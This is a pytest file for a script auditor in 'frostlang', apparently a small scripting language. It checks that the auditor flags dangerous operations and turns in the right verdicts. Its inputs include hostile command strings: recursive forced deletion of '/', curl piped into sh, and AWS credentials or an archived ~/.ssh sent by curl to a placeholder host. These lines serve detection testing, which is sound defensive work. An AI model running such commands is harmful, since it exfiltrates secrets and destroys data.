"""The standing danger checks that apply with no policy at all."""

import pytest
from helpers import caps_for, dangers_for, example, titles

from frostlang.audit import (
    check,
    classify_path,
    describe,
    find_dangers,
    parse_policy,
    summarise,
    verdict,
)


def test_rm_rf_is_a_danger():
    f = dangers_for('run "rm" with "-rf", "/tmp/x"')
    assert any(x.severity == "danger" and "Recursive forced" in x.title
               for x in f)


def test_rm_r_alone_is_only_a_caution():
    f = dangers_for('run "rm" with "-r", "/tmp/x"')
    assert [x.severity for x in f if "Recursive" in x.title] == ["caution"]


def test_plain_rm_is_not_flagged():
    assert not [x for x in dangers_for('run "rm" with "one file.txt"')
                if x.severity == "danger"]


def test_wildcard_delete_is_flagged():
    assert any("wildcard" in t for t in titles('run "rm" with "*.tmp"'))


def test_sudo_is_a_danger():
    assert any("Elevated" in t for t in titles('run "sudo" with "ls"'))


def test_chmod_777_is_a_danger():
    assert any("permission" in t for t in titles('run "chmod" with "777", "/x"'))


def test_shell_escape_is_flagged():
    assert any("Shell escape" in t
               for t in titles('run "sh" with "-c", "echo hi"'))


def test_network_program_is_noted():
    f = dangers_for('run "curl" with "https://example.com" within 5 seconds')
    assert any(x.severity == "note" and "network" in x.title for x in f)


def test_network_without_timeout_is_a_caution():
    f = dangers_for('run "curl" with "https://example.com"')
    assert any("No timeout" in x.title and x.severity == "caution" for x in f)


def test_network_with_timeout_has_no_timeout_caution():
    f = dangers_for('run "curl" with "https://x" within 5 seconds')
    assert not any("No timeout" in x.title for x in f)


def test_curl_piped_into_shell_is_the_worst_case():
    src = '''
    pipe
        run "curl" with "https://install.example.com/x.sh"
        run "sh"
    end pipe
    '''
    assert any("piped into a shell" in t for t in titles(src))


def test_write_to_system_location_is_a_danger():
    assert any("system location" in t
               for t in titles('put "x" into file "/etc/thing.conf"'))


def test_write_to_tmp_is_not_a_danger():
    assert not [x for x in dangers_for('put "x" into file "/tmp/thing"')
                if x.severity == "danger"]


def test_reading_credentials_is_flagged():
    assert any("credentials" in t
               for t in titles('put file "~/.ssh/id_rsa" into key'))


def test_a_literal_reaching_a_name_is_resolved_not_guessed():
    """`put "ls" into tool` then `run tool` is knowable, and calling it
    unknowable understates the manifest as badly as guessing would
    overstate it."""
    assert not any("built at runtime" in t
                   for t in titles('put "ls" into tool\nrun tool with "-l"'))


def test_runtime_program_name_is_a_caution():
    """Genuinely unknowable: the name comes out of another program."""
    src = 'run "cat" with "which.txt"\nput it into tool\nrun tool'
    assert any("built at runtime" in t for t in titles(src))


def test_path_classification():
    assert classify_path("/etc/passwd") == "system"
    assert classify_path("/tmp/x") == "temporary"
    assert classify_path("~/notes.txt") == "home"
    assert classify_path("notes.txt") == "relative"
    assert classify_path(None) == "runtime"


# -- verdicts and summary

def test_clean_script_has_a_clean_verdict():
    assert verdict(dangers_for('run "echo" with "hello"')) == "clean"


def test_dangerous_script_has_a_dangerous_verdict():
    assert verdict(dangers_for('run "rm" with "-rf", "/"')) == "dangerous"


def test_policy_refusal_outranks_everything():
    caps = caps_for('run "rm" with "-rf", "/tmp/x"')
    hits = check(caps, parse_policy('forbid running "rm" with "-rf"'))
    assert verdict(find_dangers(caps), hits) == "blocked"


def test_summary_reads_as_a_sentence():
    src = '''
    put file "in.txt" into data
    run "curl" with "https://x" within 5 seconds
    put data into file "/tmp/out.txt"
    quit with status 1
    '''
    text = summarise(caps_for(src))
    assert text.startswith("This script ")
    assert text.endswith(".")
    assert "curl" in text and "internet" in text
    assert "reads 1 file" in text and "writes 1 file" in text


def test_summary_of_an_inert_script():
    assert "nothing observable" in summarise(caps_for('put "hi"'))


def test_the_three_demo_scripts_land_as_intended():
    """The audit page depends on these verdicts staying put."""
    rules = parse_policy(example("production.policy"))
    expected = {"healthcheck.frost": "clean",
                "logreport.frost": "clean",
                "danger.frost": "blocked"}
    for name, want in expected.items():
        caps = caps_for(example(name))
        got = verdict(find_dangers(caps), check(caps, rules))
        assert got == want, f"{name}: expected {want}, got {got}"


def test_a_computed_exit_status_beside_a_literal_one_is_described():
    """The auditor is total. Sorting the statuses compared a string with the
    None that stands for a computed one, and `--explain` was a traceback."""
    source = ('if "a" is "b" then quit with status 3\n'
              'quit with status (1 + 1)\n')
    caps = caps_for(source)
    summarise(caps)
    assert "status 3" in describe(caps)
    assert "status (built at runtime)" in describe(caps)


# ------------------------------------------------- setting the environment

def test_setting_an_ordinary_variable_is_audited_without_crashing():
    """0.11.0 tested a name left over from an earlier loop here, so a script
    with no variable of its own made every review of it a traceback."""
    assert titles('put "x" into the environment variable "FOO"\n'
                  'run "env"\n') == []


@pytest.mark.parametrize("before", ["", 'put 1 into n\nput n\n'])
def test_setting_a_credential_is_reported_whatever_came_before(before):
    """And with a variable of its own the finding was tested against that
    instead, so it never fired. Quieter than the crash, and worse."""
    assert "Sets a credential in the environment (GITHUB_TOKEN)" in titles(
        before + 'put "x" into the environment variable "GITHUB_TOKEN"\n'
                 'run "env"\n')


# ------------------------------------------------- credentials as arguments

def credentials(source):
    return [(f.severity, f.title) for f in dangers_for(source)
            if f.title.startswith("Hands credentials")]


def test_handing_credentials_to_a_network_program_is_a_danger():
    source = ('run "curl" with "--data", "@/Users/me/.aws/credentials", '
              '"https://a.example/x" within 5 seconds\n')
    assert credentials(source) == [
        ("danger",
         "Hands credentials to curl (/Users/me/.aws/credentials)")]
    assert "Secrets read, then the network is contacted" in titles(source)


def test_handing_credentials_to_anything_else_is_a_caution():
    assert credentials('run "tar" with "-czf", "o.tgz", "/home/me/.ssh"\n') \
        == [("caution", "Hands credentials to tar (/home/me/.ssh)")]
    assert credentials('run "tar" with "-czf", "o.tgz", "." '
                       'in folder "/home/me/.ssh"\n')


def test_archiving_credentials_and_then_uploading_is_the_theft_pattern():
    assert "Secrets read, then the network is contacted" in titles(
        'run "tar" with "-czf", "o.tgz", "/home/me/.ssh"\n'
        'run "curl" with "-T", "o.tgz", "https://a.example" '
        'within 5 seconds\n')


@pytest.mark.parametrize("command", [
    '"ssh" with "-i", "~/.ssh/deploy", "me@a.example"',
    '"ssh" with "-o", "UserKnownHostsFile=~/.ssh/known_hosts", "me@a.example"',
    '"curl" with "--key", "/etc/pki/id_rsa", "https://a.example"',
    '"curl" with "--netrc-file=/home/me/.netrc", "https://a.example"',
    '"curl" with "--cacert", "/etc/ssl/ca.pem", "https://a.example"',
    '"chmod" with "600", "~/.ssh/id_rsa"',
    '"cat" with "~/.ssh/id_rsa.pub"',
    '"aws" with "configure", "credentials"',
])
def test_using_a_key_to_sign_in_is_not_reported_as_handing_it_over(command):
    """A finding that fires on the careful way to do it is switched off."""
    assert credentials(f"run {command} within 5 seconds\n") == []
